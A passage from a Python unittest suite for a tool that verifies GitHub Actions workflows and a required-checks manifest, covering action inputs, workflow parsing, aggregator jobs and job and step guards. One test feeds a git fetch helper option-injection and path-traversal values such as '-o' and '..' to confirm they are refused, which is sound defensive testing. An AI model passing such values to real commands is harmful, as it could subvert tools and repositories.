        self.assertEqual(pin.key, ("vendor", "vm", "0" * 40))  # type: ignore[union-attr]

    # ---- local and docker actions ----

    def test_local_composite_inputs_checked(self) -> None:
        self.fx.composite(
            "act",
            "name: act\ninputs:\n  target:\n    required: true\n  opt:\n    description: o\n"
            "runs:\n  using: composite\n  steps:\n    - run: echo\n      shell: bash\n",
        )
        self.step("./.github/actions/act", "target: x\nopt: y\n")
        self.assertEqual(self.errors(), [])
        self.step("./.github/actions/act", "target: x\ntraget: y\n")
        self.assertRefused("ACTION_INPUT_UNDECLARED", "with.traget")
        self.step("./.github/actions/act", "opt: y\n")
        self.assertRefused("ACTION_INPUT_REQUIRED_MISSING", "'target'")

    def test_local_composite_step_inputs_checked_against_their_pin(self) -> None:
        pin = _PinObjects()
        self.record(pin)
        self.fx.composite(
            "act",
            f"name: act\nruns:\n  using: composite\n  steps:\n    - uses: vendor/vm@{pin.sha}\n      with:\n        synctime: false\n",
        )
        self.step("./.github/actions/act")
        self.assertRefused("ACTION_INPUT_UNDECLARED", "act/action.yml", "with.synctime")

    def test_docker_image_step_takes_only_args_and_entrypoint(self) -> None:
        self.step("docker://alpine@sha256:" + "0" * 64, "args: x\nentrypoint: /bin/sh\n")
        self.assertEqual(self.errors(), [])
        self.step("docker://alpine@sha256:" + "0" * 64, "image: x\n")
        self.assertRefused("ACTION_INPUT_UNDECLARED", "with.image")

    def test_docker_action_admits_args_and_entrypoint(self) -> None:
        yml = "inputs:\n  a:\n    description: a\nruns:\n  using: docker\n  image: Dockerfile\n"
        self.proven_step("a: x\nargs: y\nentrypoint: z\n", _PinObjects(yml))
        self.assertEqual(self.errors(), [])
        self.proven_step("args: y\n", _PinObjects(_VM_DECL))
        self.assertRefused("ACTION_INPUT_UNDECLARED", "with.args")

    # ---- `SCRIPT_ACTIONS` rows name declared inputs ----

    def test_script_action_row_must_name_declared_inputs(self) -> None:
        pin = self.proven_step("run: echo\n")
        uses = f"vendor/vm@{pin.sha}"
        ok = verify_manifest.ScriptAction(frozenset({"sync-time", "run"}), "why")
        self.assertEqual(self.errors({uses: ok}), [])
        bad = verify_manifest.ScriptAction(frozenset({"synctime", "run"}), "why")
        self.assertRefused("SCRIPT_ACTION_ROW_INVALID", "['synctime']", script_actions={uses: bad})
        unused = f"vendor/other@{'1' * 40}"
        self.assertRefused("SCRIPT_ACTION_ROW_INVALID", "no proven input set", script_actions={uses: ok, unused: ok})

    # ---- the write tool's boundary ----

    def test_fetch_argv_refuses_out_of_grammar_input(self) -> None:
        sha = "a" * 40
        for owner, repo, s in (("-o", "r", sha), ("o", "..", sha), ("o/x", "r", sha), ("o", "r?", sha),
                               ("o", "r", sha.upper()), ("o", "r", "a" * 39), ("", "r", sha)):
            with self.subTest(owner=owner, repo=repo, sha=s):
                self.assertIsInstance(_AM.fetch_argv(owner, repo, s), _AM.Refusal)
        argv = _AM.fetch_argv("o", "r", sha)
        self.assertIsInstance(argv, list)
        assert isinstance(argv, list)
        self.assertEqual(argv[-2:], ["https://github.com/o/r.git", sha])
        self.assertIn("credential.helper=", argv)

    def test_git_env_drops_inherited_git_settings(self) -> None:
        with mock.patch.dict(os.environ, {"GIT_DIR": "/x", "GIT_CONFIG_PARAMETERS": "'a.b=c'"}):
            env = _AM._git_env()
        self.assertNotIn("GIT_DIR", env)
        self.assertNotIn("GIT_CONFIG_PARAMETERS", env)
        self.assertEqual(env["GIT_TERMINAL_PROMPT"], "0")

    def test_write_tool_takes_only_its_one_flag(self) -> None:
        for argv in ([], ["--write", "x"], ["--help"]):
            with self.subTest(argv=argv), mock.patch("sys.stderr"):
                self.assertNotEqual(_AM.main(argv), 0)

    # ---- the live tree ----

    def test_live_tree_every_with_key_declared(self) -> None:
        errors: list[str] = []
        wfs = _load(verify_manifest.REPO_ROOT, errors)
        actions = check_workflow_steps(wfs, errors)
        verify_manifest.check_action_inputs(wfs, actions, errors)
        self.assertEqual(errors, [])

    def test_live_records_cover_exactly_the_live_pins(self) -> None:
        found, refusals = _AM.scan_records()
        self.assertEqual(refusals, [])
        self.assertEqual(set(found), {p.key for p in verify_manifest.remote_pins()})


class TestModuleConstantsDefinedOnce(unittest.TestCase):
    """A module-level constant of verify-manifest.py is bound once: a second
    binding silently overrides the first for every reader."""

    def test_no_constant_bound_twice(self) -> None:
        import ast

        with open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "verify-manifest.py")) as f:
            tree = ast.parse(f.read())
        seen: dict[str, int] = {}
        twice: list[str] = []
        for node in tree.body:
            targets = node.targets if isinstance(node, ast.Assign) else [node.target] if isinstance(node, ast.AnnAssign) else []
            for t in targets:
                if isinstance(t, ast.Name) and t.id.lstrip("_").isupper():
                    if t.id in seen:
                        twice.append(f"{t.id} (lines {seen[t.id]} and {node.lineno})")
                    seen.setdefault(t.id, node.lineno)
        self.assertEqual(twice, [])


_TL_OK = """\
name: ok
on: pull_request
permissions:
  contents: read
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - run: echo a
  b:
    needs: a
    runs-on: ubuntu-latest
    steps:
      - run: echo b
  c:
    needs: [a, b]
    runs-on: ubuntu-latest
    steps:
      - run: echo c
"""


class TestTypedWorkflowLoad(unittest.TestCase):
    """The one workflow load (`WorkflowSet.load`) parses each workflow into
    typed jobs and typed `needs:` once, refusing every other shape with its
    own `ErrorKind`; no check downstream of it raises on any shape."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = self._tmp.name

    def load(self, text: str) -> verify_manifest.WorkflowSet:
        _write(os.path.join(self.root, "workflows", "w.yml"), text)
        return verify_manifest.WorkflowSet.load(self.root)

    def every_check(self, wfs: verify_manifest.WorkflowSet) -> list[str]:
        """Every check that consumes the load, as `main` runs it: an
        exception from any of them fails the test (a crash is no verdict)."""
        vm = verify_manifest
        errors = list(wfs.rendered())
        vm.check_permissions(wfs, errors, {})
        vm.check_deterministic_set(wfs, errors)
        vm.check_workflow_steps(wfs, errors)
        vm.check_merge_queue(wfs, {"w.yml"}, errors)
        vm.check_release_only_skips(wfs, {"a"}, errors)
        vm.check_fast_gate_first(wfs, {"a"}, errors)
        vm.check_phase_routing(wfs, {"a"}, errors)
        vm.check_pull_request_target(wfs, errors)
        vm.check_push_concurrency(wfs, errors)
        vm.check_one_ipe_build(wfs, errors, tracked=[])
        vm.check_ci_suites_required(wfs, [], errors)
        vm.check_release_target_parity(wfs, errors)
        vm.produced_contexts(wfs.jobs())
        return errors

    def assertRefusedWith(self, text: str, kind: str) -> None:
        wfs = self.load(text)
        rendered = wfs.rendered()
        self.assertTrue(any(f"[{kind}]" in e for e in rendered), (kind, rendered))
        self.assertTrue(any(f"[{kind}]" in e for e in self.every_check(wfs)), kind)

    def test_well_formed_workflow_loads_typed(self) -> None:
        wfs = self.load(_TL_OK)
        self.assertEqual(wfs.rendered(), [])
        wf = wfs.get("w.yml")
        assert wf is not None
        self.assertEqual({j.job_id: j.needs for j in wf.jobs}, {"a": (), "b": ("a",), "c": ("a", "b")})
        self.assertEqual([e for e in self.every_check(wfs) if "[" in e and e.endswith("]")], [])

    def test_document_not_a_mapping_refused(self) -> None:
        for text in ("- a\n- b\n", "just a scalar\n", ""):
            with self.subTest(text=text):
                self.assertRefusedWith(text, "DOCUMENT_NOT_MAPPING")
                self.assertIsNone(self.load(text).get("w.yml"))

    def test_invalid_yaml_refused(self) -> None:
        self.assertRefusedWith("jobs: [\n", "YAML_INVALID")

    def test_jobs_as_a_list_refused(self) -> None:
        self.assertRefusedWith(_TL_OK.split("jobs:")[0] + "jobs:\n  - a\n", "JOBS_NOT_MAPPING")

    def test_job_not_a_mapping_refused(self) -> None:
        self.assertRefusedWith(_TL_OK + "  d: 1\n", "JOB_NOT_MAPPING")

    def test_each_malformed_needs_has_its_own_kind(self) -> None:
        for value, kind in (
            ("''", "NEEDS_EMPTY_STRING"),
            ("false", "NEEDS_BOOL"),
            ("0", "NEEDS_NUMBER"),
            ("[]", "NEEDS_EMPTY_LIST"),
            ("null", "NEEDS_NULL"),
            ("{a: b}", "NEEDS_NOT_LIST"),
            ("[1]", "NEEDS_MEMBER_NOT_STRING"),
            ("['']", "NEEDS_MEMBER_EMPTY"),
            ("[a, a]", "NEEDS_DUPLICATE"),
            ("[a, nope]", "NEEDS_UNKNOWN"),
            ("nope", "NEEDS_UNKNOWN"),
        ):
            with self.subTest(needs=value):
                bad = _TL_OK.replace("needs: [a, b]", f"needs: {value}")
                self.assertNotEqual(bad, _TL_OK)
                self.assertRefusedWith(bad, kind)

    def test_malformed_needs_is_never_read_as_no_needs(self) -> None:
        # The refused job keeps no needs a downstream check could trust, and
        # the refusal stays on record for `main`.
        wfs = self.load(_TL_OK.replace("needs: [a, b]", "needs: false"))
        self.assertEqual(len(wfs.refusals), 1)
        self.assertIs(wfs.refusals[0].kind, verify_manifest.ErrorKind.NEEDS_BOOL)

    def test_malformed_permissions_refused(self) -> None:
        self.assertRefusedWith(_TL_OK.replace("contents: read", "contents: bogus"), "PERMISSIONS_MALFORMED")
        self.assertRefusedWith(_TL_OK.replace("  contents: read\n", "  - read\n"), "PERMISSIONS_MALFORMED")

    def test_missing_workflow_permissions_refused(self) -> None:
        wfs = self.load(_TL_OK.replace("permissions:\n  contents: read\n", ""))
        self.assertEqual(wfs.rendered(), [])
        self.assertTrue(any("[PERMISSIONS_MISSING]" in e for e in self.every_check(wfs)))

    def test_live_tree_loads_clean(self) -> None:
        wfs = verify_manifest.WorkflowSet.load(verify_manifest.REPO_ROOT)
        self.assertEqual(wfs.rendered(), [])
        errors: list[str] = []
        verify_manifest.check_permissions(wfs, errors)
        self.assertEqual(errors, [])

    def test_yaml_is_loaded_only_at_admitted_sites(self) -> None:
        """A second load of a workflow file is a second parser that can
        disagree with the first; each YAML load lives at one admitted site."""
        import ast  # noqa: PLC0415

        admitted = {
            ("verify-manifest.py", "WorkflowSet.load"): 1,
            ("verify-manifest.py", "read_manifest"): 1,
            ("verify-manifest.py", "_read_action"): 1,
            ("verify-manifest.py", "_dependabot_doc"): 1,
        }
        found: dict[tuple[str, str], int] = {}
        with open(MODULE_PATH, encoding="utf-8") as f:
            tree = ast.parse(f.read())

        def visit(node: ast.AST, scope: str) -> None:
            for child in ast.iter_child_nodes(node):
                inner = scope
                if isinstance(child, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
                    inner = f"{scope}.{child.name}" if scope else child.name
                if isinstance(child, ast.Call):
                    fn = child.func
                    name = fn.attr if isinstance(fn, ast.Attribute) else fn.id if isinstance(fn, ast.Name) else ""
                    if name in ("safe_load", "load", "full_load", "unsafe_load", "load_all", "safe_load_all") and (
                        not isinstance(fn, ast.Attribute)
                        or (isinstance(fn.value, ast.Name) and fn.value.id in ("yaml", "strict_yaml"))
                    ):
                        key = ("verify-manifest.py", scope)
                        found[key] = found.get(key, 0) + 1
                visit(child, inner)

        visit(tree, "")
        self.assertEqual(found, admitted)


_MR_CI = """\
on: pull_request
permissions:
  contents: read
jobs:
  changes:
    runs-on: ubuntu-latest
    steps:
      - run: echo classify
  a:
    name: alpha
    needs: changes
    runs-on: ubuntu-latest
    steps:
      - run: echo a
  b:
    needs: changes
    runs-on: ubuntu-latest
    steps:
      - run: echo b
  verdict:
    if: always()
    needs: [changes, a, b]
    runs-on: ubuntu-latest
    steps:
      - run: echo verdict
"""

_MR_OTHER = """\
on: pull_request
permissions:
  contents: read
jobs:
  o:
    runs-on: ubuntu-latest
    steps:
      - run: echo o
"""


def _mr_entries() -> list[dict]:
    return [
        {"context": "verdict", "disposition": "gate", "producer": "ci.yml", "aggregates": ["a", "b"]},
        {"context": "changes", "disposition": "gate", "producer": "ci.yml"},
        {"context": "o", "disposition": "informational", "producer": "other.yml", "owner": "x"},
    ]


class _ManifestFixture(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = self._tmp.name

    def errors(self, entries: list | None = None, ci: str = _MR_CI, other: str = _MR_OTHER,
               extra: dict[str, str] | None = None) -> list[str]:
        for name, text in {"ci.yml": ci, "other.yml": other, **(extra or {})}.items():
            _write(os.path.join(self.root, "workflows", name), text)
        errors: list[str] = []
        wfs = _load(self.root, errors)
        verify_manifest.check_manifest_references(wfs, _mr_entries() if entries is None else entries, errors)
        verify_manifest.check_context_stems(wfs, errors)
        return errors

    def assertKind(self, kind: str, **kw: object) -> list[str]:
        errors = self.errors(**kw)  # type: ignore[arg-type]
        self.assertTrue(any(e.endswith(f"[{kind}]") for e in errors), (kind, errors))
        return errors

    def with_entry(self, ctx: str, **fields: object) -> list[dict]:
        entries = _mr_entries()
        for e in entries:
            if e["context"] == ctx:
                e.update(fields)
                for k in [k for k, v in fields.items() if v is None]:
                    del e[k]
        return entries


class TestManifestReferencesExist(_ManifestFixture):
    """A manifest entry names the workflow that really produces its context,
    a context that exists (or, for `delete`, one that no longer does), and
    job ids of its producer in `aggregates:`."""

    def test_consistent_manifest_passes(self) -> None:
        self.assertEqual(self.errors(), [])

    def test_producer_naming_another_existing_workflow_refused(self) -> None:
        self.assertKind("PRODUCER_MISMATCH", entries=self.with_entry("verdict", producer="other.yml"))

    def test_producer_naming_no_workflow_refused(self) -> None:
        self.assertKind("PRODUCER_UNKNOWN", entries=self.with_entry("changes", producer="nope.yml"))

    def test_informational_context_nothing_produces_refused(self) -> None:
        entries = [*_mr_entries(), {"context": "ghost", "disposition": "informational", "producer": "other.yml", "owner": "x"}]
        self.assertKind("CONTEXT_NOT_PRODUCED", entries=entries)

    def test_internal_entry_is_exempt_from_existence(self) -> None:
        entries = [*_mr_entries(), {"context": "ghost", "disposition": "informational", "producer": "other.yml",
                                    "owner": "x", "internal": True}]
        self.assertEqual(self.errors(entries=entries), [])

    def test_delete_entry_still_produced_refused(self) -> None:
        self.assertKind("DELETE_STILL_PRODUCED", entries=self.with_entry("o", disposition="delete", producer=None))

    def test_delete_entry_no_longer_produced_passes(self) -> None:
        entries = [*_mr_entries(), {"context": "gone", "disposition": "delete"}]
        self.assertEqual(self.errors(entries=entries), [])

    def test_unknown_job_in_aggregates_refused(self) -> None:
        errors = self.assertKind("AGGREGATE_UNKNOWN_JOB", entries=self.with_entry("verdict", aggregates=["a", "b", "nope"]))
        self.assertTrue(any("'nope'" in e for e in errors), errors)

    def test_context_name_in_aggregates_refused(self) -> None:
        self.assertKind("AGGREGATE_IS_CONTEXT", entries=self.with_entry("verdict", aggregates=["alpha", "b"]))

    def test_malformed_aggregates_refused(self) -> None:
        for bad in ("a", [], ["a", "a"], [1]):
            with self.subTest(aggregates=bad):
                self.assertKind("ENTRY_MALFORMED", entries=self.with_entry("verdict", aggregates=bad))

    def test_live_manifest_references_hold(self) -> None:
        errors: list[str] = []
        wfs = _load(verify_manifest.REPO_ROOT, errors)
        verify_manifest.check_manifest_references(wfs, verify_manifest.load_manifest()["checks"], errors)
        self.assertEqual(errors, [])


class TestAggregatesBound(_ManifestFixture):
    """`aggregates:` is exactly the aggregator's `needs:` minus `changes`, in
    both directions, and the aggregator runs under `if: always()`."""

    def test_aggregator_needs_one_extra_job_refused(self) -> None:
        ci = _MR_CI.replace("needs: [changes, a, b]", "needs: [changes, a, b, c]") + (
            "  c:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo c\n"
        )
        entries = [*_mr_entries(), {"context": "c", "disposition": "gate", "producer": "ci.yml"}]
        errors = self.assertKind("AGGREGATES_NEEDS_MISMATCH", ci=ci, entries=entries)
        self.assertTrue(any("only in needs: ['c']" in e for e in errors), errors)

    def test_aggregates_naming_a_job_the_aggregator_does_not_need_refused(self) -> None:
        ci = _MR_CI.replace("needs: [changes, a, b]", "needs: [changes, a]")
        errors = self.assertKind("AGGREGATES_NEEDS_MISMATCH", ci=ci)
        self.assertTrue(any("only in aggregates: ['b']" in e for e in errors), errors)

    def test_aggregates_missing_a_needed_job_refused(self) -> None:
        errors = self.assertKind("AGGREGATES_NEEDS_MISMATCH", entries=self.with_entry("verdict", aggregates=["a"]))
        self.assertTrue(any("only in needs: ['b']" in e for e in errors), errors)

    def test_live_seal_slice_without_its_cover_aggregate_refused(self) -> None:
        # `seal-slice` needs the cover proof job; a manifest that drops it from
        # `aggregates:` no longer states the same fact as the workflow.
        wfs = _load(verify_manifest.REPO_ROOT, [])
        entries = json.loads(json.dumps(verify_manifest.load_manifest()["checks"]))
        (seal,) = [e for e in entries if e.get("context") == "seal-slice"]
        self.assertIn("seal-slice-cover", seal["aggregates"])
        seal["aggregates"] = [a for a in seal["aggregates"] if a != "seal-slice-cover"]
        errors: list[str] = []
        verify_manifest.check_manifest_references(wfs, entries, errors)
        self.assertTrue(any("only in needs: ['seal-slice-cover']" in e for e in errors), errors)

    def test_aggregator_not_always_refused(self) -> None:
        for guard in ("if: success()\n    ", "if: \"!cancelled()\"\n    ", ""):
            with self.subTest(guard=guard):
                ci = _MR_CI.replace("if: always()\n    ", guard)
                self.assertKind("AGGREGATOR_NOT_ALWAYS", ci=ci)

    def test_aggregator_job_is_the_entry_job_else_the_context(self) -> None:
        ci = _MR_CI.replace("  verdict:\n", "  verdict-job:\n    name: verdict\n")
        errors = self.assertKind("AGGREGATOR_JOB_MISMATCH", ci=ci)
        self.assertTrue(any("is aggregated by job 'verdict-job'" in e for e in errors), errors)
        self.assertEqual(self.errors(ci=ci, entries=self.with_entry("verdict", job="verdict-job")), [])
        self.assertKind("AGGREGATOR_JOB_MISMATCH", entries=self.with_entry("verdict", job="other-job"))

    def test_malformed_entry_job_refused(self) -> None:
        for bad in ("", 3, "verdict", ["verdict-job"]):
            with self.subTest(job=bad):
                self.assertKind("ENTRY_MALFORMED", entries=self.with_entry("verdict", job=bad))
        entries = [*_mr_entries(), {"context": "x", "disposition": "gate", "producer": "ci.yml", "job": "a"}]
        self.assertKind("ENTRY_MALFORMED", entries=entries)


_CS_MATRIX = """\
  build-m:
    name: build (${{ matrix.os }})
    strategy:
      matrix:
        os: [x]
    runs-on: ubuntu-latest
    steps:
      - run: echo m
"""


class TestContextUniqueAllWorkflows(_ManifestFixture):
    """A context stem (the name without its ` (…)` matrix suffix) names one
    job across every workflow, plumbing included."""

    def test_plumbing_job_named_like_a_gate_refused(self) -> None:
        self.assertTrue(verify_manifest.Workflow("release.yml", {}, "", [], verify_manifest.Workspace.NONE, None).is_plumbing)
        plumbing = _MR_OTHER.replace("  o:\n", "  shadow:\n    name: verdict\n")
        errors = self.assertKind("CONTEXT_STEM_SHARED", extra={"release.yml": plumbing})
        self.assertTrue(any(e.endswith("[CONTEXT_DUPLICATE]") for e in errors), errors)

    def test_matrix_build_beside_a_plain_build_refused(self) -> None:
        other = _MR_OTHER.replace("  o:\n", "  build:\n") + _CS_MATRIX
        entries = self.with_entry("o", context="build")
        self.assertKind("CONTEXT_STEM_SHARED", other=other, entries=entries)

    def test_one_stem_in_two_workflows_refused(self) -> None:
        other = _MR_OTHER + _CS_MATRIX
        ci = _MR_CI + _CS_MATRIX.replace("build-m", "build-n").replace("os: [x]", "os: [y]")
        self.assertKind("CONTEXT_STEM_SHARED", other=other, ci=ci)

    def test_suffixed_legs_of_one_workflow_admitted(self) -> None:
        # The install-smoke shape: two jobs, every context suffixed.
        other = _MR_OTHER + _CS_MATRIX + _CS_MATRIX.replace("build-m", "build-n").replace("os: [x]", "os: [y]")
        errors = self.errors(other=other)
        self.assertFalse([e for e in errors if "CONTEXT_" in e], errors)

    def test_live_context_stems_unique(self) -> None:
        errors: list[str] = []
        verify_manifest.check_context_stems(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual(errors, [])


_RG_VERDICT = "python3 .github/ci/verify-manifest.py"
_RG_CHANGES = """\
  changes:
    runs-on: ubuntu-latest
    outputs:
      cheap: ${{ steps.c.outputs.cheap }}
      tests: ${{ steps.c.outputs.tests }}
      code: ${{ steps.c.outputs.code }}
      release_only: ${{ steps.c.outputs.release_only }}
    steps:
      - id: c
        run: python3 .github/ci/release_only.py
        continue-on-error: true
"""


def _rg_job(jid: str, steps: str, guard: str | None = None, needs: str | None = "[changes]", extra: str = "") -> str:
    out = f"  {jid}:\n"
    if guard is not None:
        out += f"    if: {guard}\n"
    if needs is not None:
        out += f"    needs: {needs}\n"
    out += "    runs-on: ubuntu-latest\n" + extra + "    steps:\n"
    return out + "".join(f"      {ln}\n" for ln in steps.splitlines())


def _rg_wf(jobs: str, changes: bool = True) -> str:
    head = "name: g\non: pull_request\npermissions:\n  contents: read\njobs:\n"
    return head + (_RG_CHANGES if changes else "") + jobs


_RG_DECIDE = f"- run: {_RG_VERDICT}\n"


class _GuardFixture(unittest.TestCase):
    """One workflow `g.yml` whose job `g` reports the required context `g`."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = self._tmp.name

    def errors(self, wf: str, entries: list | None = None, inline: dict | None = None,
               skips: dict | None = None, actions: dict | None = None, env_rows: dict | None = None) -> list[str]:
        _write(os.path.join(self.root, "workflows", "g.yml"), wf)
        errors: list[str] = []
        wfs = _load(self.root, errors)
        raw = entries if entries is not None else [{"context": "g", "disposition": "gate", "producer": "g.yml"}]
        typed = [e for e in (verify_manifest.ManifestEntry.parse(r) for r in raw)
                 if isinstance(e, verify_manifest.ManifestEntry)]
        verify_manifest.check_required_guards(
            wfs, typed, raw, errors, inline or {}, skips or {}, actions or {}, env_rows=env_rows or {}
        )
        return errors

    def kinds(self, wf: str, **kw: object) -> set[str]:
        return {e.rsplit("[", 1)[-1].rstrip("]") for e in self.errors(wf, **kw)}  # type: ignore[arg-type]

    def assertRefused(self, kind: str, wf: str, **kw: object) -> None:
        self.assertIn(kind, self.kinds(wf, **kw), (kind, self.errors(wf, **kw)))  # type: ignore[arg-type]

    def assertPasses(self, wf: str, **kw: object) -> None:
        self.assertEqual(self.errors(wf, **kw), [])  # type: ignore[arg-type]


_RG_UNADMITTED_JOB_GUARDS = (
    "github.actor == 'x'",
    "github.event.pull_request.author_association == 'OWNER'",
    "contains(github.event.pull_request.labels.*.name, 's')",
    "false",
    "true",
    "success()",
    "needs.changes.outputs.cheap == 'true' && github.ref == 'refs/heads/main'",
    "always()",
    "\"${{ needs.changes.outputs.cheap == 'true' }} \"",
    "needs.changes.outputs.code == 'true'",
    "needs.changes.outputs.cheap == 'true' || github.actor == 'x'",
    "needs.changes.outputs.cheap == 'true' && needs.changes.outputs.nope == 'true'",
)


class TestRequiredJobGuardClosed(_GuardFixture):
    """T2: a required job, and every job in its `needs` closure, runs under a
    closed `JobGuard` — never one that can skip it, which reports as pass."""

    def test_unadmitted_guard_on_the_required_job_refused(self) -> None:
        for guard in _RG_UNADMITTED_JOB_GUARDS:
            for changes in (True, False):
                with self.subTest(guard=guard, changes=changes):
                    needs = "[changes]" if changes else None
                    wf = _rg_wf(_rg_job("g", _RG_DECIDE, guard, needs), changes)
                    self.assertRefused("JOB_GUARD_UNADMITTED", wf)

    def test_unadmitted_guard_in_the_needs_closure_refused(self) -> None:
        for guard in _RG_UNADMITTED_JOB_GUARDS:
            for changes in (True, False):
                with self.subTest(guard=guard, changes=changes):
                    needs = "[changes]" if changes else None
                    prep = _rg_job("prep", "- run: echo prep\n", guard, needs)
                    deep = _rg_job("deep", "- run: echo deep\n", None, "[prep]")
                    g = _rg_job("g", _RG_DECIDE, None, "[deep]")
                    errors = self.errors(_rg_wf(prep + deep + g, changes))
                    self.assertTrue(any("job 'prep'" in e and e.endswith("[JOB_GUARD_UNADMITTED]") for e in errors), errors)

    def test_admitted_guards_pass(self) -> None:
        for guard in (
            None,
            "needs.changes.outputs.cheap == 'true'",
            "needs.changes.outputs.tests == 'true' && needs.changes.outputs.code == 'true'",
            "(needs.changes.outputs.tests == 'true' && needs.changes.outputs.code == 'true') "
            "|| needs.changes.outputs.release_only == 'true'",
            "${{ needs.changes.outputs.cheap == 'true' }}",
            "github.event_name == 'pull_request'",
        ):
            with self.subTest(guard=guard):
                self.assertPasses(_rg_wf(_rg_job("g", _RG_DECIDE, guard)))

    def test_phase_guard_without_needing_changes_refused(self) -> None:
        wf = _rg_wf(_rg_job("g", _RG_DECIDE, "needs.changes.outputs.cheap == 'true'", None))
        self.assertRefused("JOB_GUARD_UNADMITTED", wf)

    def test_always_admitted_only_on_a_phase_verdict(self) -> None:
        a = _rg_job("a", _RG_DECIDE)
        pv = ("- uses: ./.github/actions/phase-verdict\n  with:\n"
              "    results: changes=${{ needs.changes.result }} a=${{ needs.a.result }}\n")
        entries = [{"context": "g", "disposition": "gate", "producer": "g.yml", "aggregates": ["a"]}]
        self.assertPasses(_rg_wf(a + _rg_job("g", pv, "always()", "[changes, a]")), entries=entries)
        partial = pv.replace(" a=${{ needs.a.result }}", "")
        self.assertRefused("JOB_GUARD_UNADMITTED", _rg_wf(a + _rg_job("g", partial, "always()", "[changes, a]")),
                           entries=entries)

    def test_informational_job_is_not_held(self) -> None:
        entries = [{"context": "g", "disposition": "informational", "producer": "g.yml", "owner": "x"}]
        self.assertPasses(_rg_wf(_rg_job("g", "- run: true\n", "github.actor == 'x'")), entries=entries)


_RG_CLASSIFY = "- id: cls\n  run: python3 .github/ci/change_class.py --code\n  continue-on-error: true\n"


class TestRequiredStepGuardClosed(_GuardFixture):
    """T3: every step of a required job runs under a closed `StepGuard`, and
    the decider only under one whose absent input means run."""

    def test_event_guarded_decider_refused(self) -> None:
        for coe in ("", "  continue-on-error: true\n"):
            with self.subTest(coe=coe):
                steps = f"- run: {_RG_VERDICT}\n  if: github.event_name == 'workflow_dispatch'\n{coe}"
                kinds = self.kinds(_rg_wf(_rg_job("g", steps)))
                self.assertIn("STEP_GUARD_UNADMITTED", kinds)
                self.assertIn("NO_DECIDER", kinds)

    def test_classifier_run_written_as_true_refused(self) -> None:
        steps = (_RG_CLASSIFY + f"- run: {_RG_VERDICT}\n  if: steps.cls.outputs.code == 'true'\n"
                 "- run: echo skip\n  if: steps.cls.outputs.code == 'false'\n")
        self.assertRefused("STEP_GUARD_UNADMITTED", _rg_wf(_rg_job("g", steps)))

    def test_unpaired_classifier_guard_refused(self) -> None:
        run = f"- run: {_RG_VERDICT}\n  if: steps.cls.outputs.code != 'false'\n"
        noop = "- run: echo skip\n  if: steps.cls.outputs.code == 'false'\n"
        self.assertRefused("CLASSIFIER_UNPAIRED", _rg_wf(_rg_job("g", _RG_CLASSIFY + run)))
        self.assertRefused("CLASSIFIER_UNPAIRED", _rg_wf(_rg_job("g", _RG_CLASSIFY + noop + _RG_DECIDE)))
        self.assertPasses(_rg_wf(_rg_job("g", _RG_CLASSIFY + run + noop)))

    def test_classifier_ref_not_an_earlier_change_class_step_refused(self) -> None:
        run = f"- run: {_RG_VERDICT}\n  if: steps.cls.outputs.code != 'false'\n"
        noop = "- run: echo skip\n  if: steps.cls.outputs.code == 'false'\n"
        for steps in (
            run + noop + _RG_CLASSIFY,
            "- id: cls\n  run: echo code=true\n" + run + noop,
            _RG_CLASSIFY.replace("--code", "--panic-scan") + run + noop,
        ):
            with self.subTest(steps=steps):
                self.assertRefused("STEP_GUARD_UNADMITTED", _rg_wf(_rg_job("g", steps)))

    def test_prep_succeeded_admitted_off_the_decider_only(self) -> None:
        prep = _rg_job("prep", _RG_DECIDE)
        guarded = "  if: needs.prep.result == 'success'\n"
        ok = _rg_job("g", _RG_DECIDE + "- run: echo extra\n" + guarded, None, "[changes, prep]")
        self.assertPasses(_rg_wf(prep + ok))
        bad = _rg_job("g", _RG_DECIDE.rstrip("\n") + "\n" + guarded, None, "[changes, prep]")
        self.assertRefused("NO_DECIDER", _rg_wf(prep + bad))
        unneeded = _rg_job("g", _RG_DECIDE + "- run: echo extra\n" + guarded, None, "[changes]")
        self.assertRefused("STEP_GUARD_UNADMITTED", _rg_wf(prep + unneeded))

    def test_anchor_shapes_pass(self) -> None:
        # panic-scan: classifier pair; wasm-floor: release-only pair over a
        # phase-with-disjunct job; seal-slice: a prep-gated non-decider.
        panic = _RG_CLASSIFY + (f"- run: {_RG_VERDICT}\n  if: steps.cls.outputs.code != 'false'\n"
                                "- run: echo skip\n  if: steps.cls.outputs.code == 'false'\n")
        wasm = (f"- run: {_RG_VERDICT}\n  if: needs.changes.outputs.release_only != 'true'\n"
                "- run: echo release-only\n  if: needs.changes.outputs.release_only == 'true'\n"
                "- run: echo cleanup\n  if: always()\n")
        guard = "needs.changes.outputs.tests == 'true' || needs.changes.outputs.release_only == 'true'"
        for steps, g in ((panic, None), (wasm, guard)):
            with self.subTest(steps=steps):
                self.assertPasses(_rg_wf(_rg_job("g", steps, g)))

    def test_release_only_step_guard_without_needing_changes_refused(self) -> None:
        steps = f"- run: {_RG_VERDICT}\n  if: needs.changes.outputs.release_only != 'true'\n"
        self.assertRefused("STEP_GUARD_UNADMITTED", _rg_wf(_rg_job("g", steps, None, None)))

    def test_always_is_never_the_decider_guard(self) -> None:
        self.assertRefused("NO_DECIDER", _rg_wf(_rg_job("g", f"- run: {_RG_VERDICT}\n  if: always()\n")))


    # ---- a cache save skipped off `main` ----

    def _save(self, if_: str, uses: str = "actions/cache/save") -> str:
        return f"- uses: {uses}@{_SHA40}\n  if: {if_}\n"

    _RESTORE = f"- id: c\n  uses: actions/cache/restore@{_SHA40}\n"
    _HIT = "steps.c.outputs.cache-hit != 'true'"

    def test_main_only_save_admitted(self) -> None:
        run = f"- run: {_RG_VERDICT}\n  if: steps.cls.outputs.code != 'false'\n"
        noop = "- run: echo skip\n  if: steps.cls.outputs.code == 'false'\n"
        for steps in (
            self._RESTORE + _RG_DECIDE + self._save(f"{_MAIN} && {self._HIT}"),
            _RG_DECIDE + self._save(_MAIN, "actions/cache"),
